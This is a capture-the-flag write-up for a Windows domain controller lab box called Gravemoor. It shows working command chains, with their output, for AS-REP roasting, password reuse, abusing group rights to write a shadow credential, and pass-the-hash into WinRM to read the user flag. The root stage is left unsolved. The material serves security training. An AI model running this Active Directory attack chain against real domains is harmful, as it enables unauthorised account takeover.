## The box

Gravemoor is a medium Windows domain controller. This writeup covers the chain to the user flag, which is the stage we captured. The root stage on this box stayed unsolved, and the lanes we chased for it are documented at the end.

## AS-REP roast and password reuse

The service account svc_helpdesk has preauth disabled, so the roast comes straight back and cracks to a friendly password:

```bash
$ impacket-GetNPUsers gravemoor.ulfr/ -no-pass -usersfile users.txt
$krb5asrep$23$svc_helpdesk@GRAVEMOOR.ULFR:...
$ # hashcat -m 18200: BettyBoop07!
```

The same password opens a.asante, the helpdesk tier one account:

```bash
$ nxc smb 10.10.112.28 -u svc_helpdesk -p 'BettyBoop07!'
SMB 10.10.112.28 445 DC01 [+] gravemoor.ulfr\svc_helpdesk:BettyBoop07!
$ nxc smb 10.10.112.28 -u a.asante -p 'BettyBoop07!'
SMB 10.10.112.28 445 DC01 [+] gravemoor.ulfr\a.asante:BettyBoop07!
```

![the AS-REP roast and the reused password](images/gravemoor/t1_asrep.png)

## Helpdesk rights into WinRM

BloodHound shows a.asante holds AddMember on HELPDESKOPS, and HELPDESKOPS holds AddKeyCredentialLink on winrm_svc. Joining the group grants the shadow credential write, and the winrm_svc credential unlocks WinRM:

```bash
$ bloodyAD --host 10.10.112.28 -d gravemoor.ulfr -u a.asante -p 'BettyBoop07!' \
    add groupMember HELPDESKOPS a.asante
[+] a.asante added to HELPDESKOPS
$ pywhisker -d gravemoor.ulfr -u a.asante -p 'BettyBoop07!' --target winrm_svc --action add
[+] Updated the msDS-KeyCredentialLink attribute of the target object
$ nxc winrm 10.10.112.28 -u winrm_svc -H 757d445368902318bda6fc709fbc254f
WINRM 10.10.112.28 5985 DC01 [+] gravemoor.ulfr\winrm_svc (Pwn3d!)
$ nxc winrm 10.10.112.28 -u winrm_svc -H 757d445368902318bda6fc709fbc254f \
    -X 'type C:\Users\winrm_svc\Desktop\user.txt'
nestcon{user_5451f9b9c04fde02}
```

![the helpdesk chain and the user flag](images/gravemoor/t2_user.png)

## The root stage

The root flag was not captured. The lanes that were chased: t.boateng's password into the GmsaReaders group and the gmsa_auto managed password for an administrative GMSA, and ca_operator into an ESC7 route. The KDC also refused PKINIT on this build, which killed the certificate path for the shadow credentials. The box snapshots restore its AD state on reboot, so persistence attempts get scrubbed. Everything else here is the verified part of the box.
